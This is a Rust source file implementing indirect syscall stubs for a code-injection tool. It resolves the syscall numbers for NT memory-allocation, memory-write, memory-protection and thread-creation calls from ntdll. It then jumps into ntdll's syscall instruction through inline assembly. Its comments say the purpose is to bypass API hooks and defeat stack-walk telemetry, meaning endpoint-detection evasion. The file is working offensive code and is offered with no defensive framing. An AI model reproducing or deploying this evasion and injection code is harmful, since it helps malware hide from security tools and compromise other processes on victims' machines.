// syscall.rs
// Indirect syscall stubs for the four injection primitives.
//
// SSN resolution: LoadLibraryA("ntdll.dll") + GetProcAddress gives us the real
// ntdll stub address even when hooked. We parse `4C 8B D1 B8 <lo> <hi>` to
// extract the SSN and scan for `0F 05` to get the syscall instruction address.
//
// Execution: each asm stub sets eax=SSN, r10=rcx (arg1), then jumps to the
// ntdll `syscall` instruction.  The kernel return address is therefore inside
// ntdll — not inside our allocation — which defeats stack-walk telemetry.
//
// No nightly features required.  global_asm! with Intel syntax is stable.

use std::ffi::c_void;
use crate::dynload;
use core::arch::global_asm;

// ── Per-function state (SSN + syscall instruction address) ────────────────────
// #[no_mangle] so they are reachable by name from global_asm below.

#[no_mangle] pub static mut NT_ALLOC_SSN:    u16   = 0;
#[no_mangle] pub static mut NT_ALLOC_ADDR:   usize = 0;
#[no_mangle] pub static mut NT_WRITE_SSN:    u16   = 0;
#[no_mangle] pub static mut NT_WRITE_ADDR:   usize = 0;
#[no_mangle] pub static mut NT_PROTECT_SSN:  u16   = 0;
#[no_mangle] pub static mut NT_PROTECT_ADDR: usize = 0;
#[no_mangle] pub static mut NT_THREAD_SSN:   u16   = 0;
#[no_mangle] pub static mut NT_THREAD_ADDR:  usize = 0;

// ── Stub resolution ───────────────────────────────────────────────────────────

/// Parse an ntdll function stub to extract (SSN, syscall_instruction_address).
/// Returns None if the stub doesn't look like a normal NT syscall (e.g. hooked
/// with a far-jmp overwrite that removed the `4C 8B D1 B8` prefix entirely).
unsafe fn parse_stub(fn_ptr: *const u8) -> Option<(u16, usize)> {
    let stub = std::slice::from_raw_parts(fn_ptr, 32);

    // Find `4C 8B D1 B8` (mov r10,rcx; mov eax,...) — the SSN follows.
    // If hooked, this pattern may be at a non-zero offset but still present.
    let ssn_off = stub.windows(4).position(|w| w == [0x4C, 0x8B, 0xD1, 0xB8])?;
    let ssn = u16::from_le_bytes([stub[ssn_off + 4], stub[ssn_off + 5]]);

    // Find `0F 05` (syscall instruction).
    let sc_off = stub.windows(2).position(|w| w == [0x0F, 0x05])?;
    let syscall_addr = fn_ptr.add(sc_off) as usize;

    Some((ssn, syscall_addr))
}

/// Resolve all four NT syscall stubs.  Must be called once before any injection.
/// Returns false if any lookup fails (ntdll not loaded, or stub unrecognisable).
pub unsafe fn init_syscalls() -> bool {
    let entries: &[(&[u8], *mut u16, *mut usize)] = &[
        (dynload::N_NT_ALLOC,    &raw mut NT_ALLOC_SSN,    &raw mut NT_ALLOC_ADDR),
        (dynload::N_NT_WRITE,    &raw mut NT_WRITE_SSN,    &raw mut NT_WRITE_ADDR),
        (dynload::N_NT_PROTECT,  &raw mut NT_PROTECT_SSN,  &raw mut NT_PROTECT_ADDR),
        (dynload::N_NT_THREAD,   &raw mut NT_THREAD_SSN,   &raw mut NT_THREAD_ADDR),
    ];

    for &(name_enc, ssn_ptr, addr_ptr) in entries {
        let raw = match dynload::nt_raw(name_enc) {
            Some(p) => p as *const u8,
            None    => return false,
        };
        let (ssn, addr) = match parse_stub(raw) {
            Some(pair) => pair,
            None       => return false,
        };
        *ssn_ptr  = ssn;
        *addr_ptr = addr;
    }
    true
}

// ── Indirect syscall asm stubs ────────────────────────────────────────────────
//
// Each stub:
//   movzx eax, word ptr [rip + NT_*_SSN]   — load SSN into eax (zero-extend)
//   mov r11, qword ptr [rip + NT_*_ADDR]   — load syscall instruction address
//   mov r10, rcx                           — Windows syscall ABI: arg1 → r10
//   jmp r11                                — jump to ntdll syscall instruction
//
// r11 is a volatile scratch register; the kernel clobbers it anyway.
// Stack args (5+) are already at [rsp+0x28..] as set up by the caller.
// After the kernel returns, execution falls to the `ret` in ntdll immediately
// following the `syscall` instruction, returning to our caller normally.

global_asm!(
    ".global nt_alloc_virtual_memory",
    "nt_alloc_virtual_memory:",
    "    movzx eax, word ptr [rip + NT_ALLOC_SSN]",
    "    mov r11, qword ptr [rip + NT_ALLOC_ADDR]",
    "    mov r10, rcx",
    "    jmp r11",

    ".global nt_write_virtual_memory",
    "nt_write_virtual_memory:",
    "    movzx eax, word ptr [rip + NT_WRITE_SSN]",
    "    mov r11, qword ptr [rip + NT_WRITE_ADDR]",
    "    mov r10, rcx",
    "    jmp r11",

    ".global nt_protect_virtual_memory",
    "nt_protect_virtual_memory:",
    "    movzx eax, word ptr [rip + NT_PROTECT_SSN]",
    "    mov r11, qword ptr [rip + NT_PROTECT_ADDR]",
    "    mov r10, rcx",
    "    jmp r11",

    ".global nt_create_thread_ex",
    "nt_create_thread_ex:",
    "    movzx eax, word ptr [rip + NT_THREAD_SSN]",
    "    mov r11, qword ptr [rip + NT_THREAD_ADDR]",
    "    mov r10, rcx",
    "    jmp r11",
);

// ── Rust extern declarations matching the asm stubs ───────────────────────────

extern "system" {
    /// NtAllocateVirtualMemory — indirect syscall stub.
    /// Equivalent to VirtualAllocEx but bypasses kernel32/ntdll inline hooks.
    /// BaseAddress and RegionSize are in/out: pass &mut ptr and &mut size.
    pub fn nt_alloc_virtual_memory(
        process_handle:  *mut c_void,   // -1 = current process
        base_address:    *mut *mut c_void,
        zero_bits:       usize,
        region_size:     *mut usize,
        allocation_type: u32,
        protect:         u32,
    ) -> i32;

    /// NtWriteVirtualMemory — indirect syscall stub.
    pub fn nt_write_virtual_memory(
        process_handle:   *mut c_void,
        base_address:     *mut c_void,
        buffer:           *const c_void,
        bytes_to_write:   usize,
        bytes_written:    *mut usize,
    ) -> i32;

    /// NtProtectVirtualMemory — indirect syscall stub.
    /// BaseAddress and RegionSize are in/out pointers.
    pub fn nt_protect_virtual_memory(
        process_handle: *mut c_void,
        base_address:   *mut *mut c_void,
        region_size:    *mut usize,
        new_protect:    u32,
        old_protect:    *mut u32,
    ) -> i32;

    /// NtCreateThreadEx — indirect syscall stub.
    /// Replaces CreateRemoteThread without going through kernel32.
    pub fn nt_create_thread_ex(
        thread_handle:     *mut *mut c_void,
        desired_access:    u32,
        object_attributes: *const c_void,
        process_handle:    *mut c_void,
        start_routine:     *const c_void,
        argument:          *const c_void,
        create_flags:      u32,
        zero_bits:         usize,
        stack_size:        usize,
        maximum_stack:     usize,
        attribute_list:    *const c_void,
    ) -> i32;
}
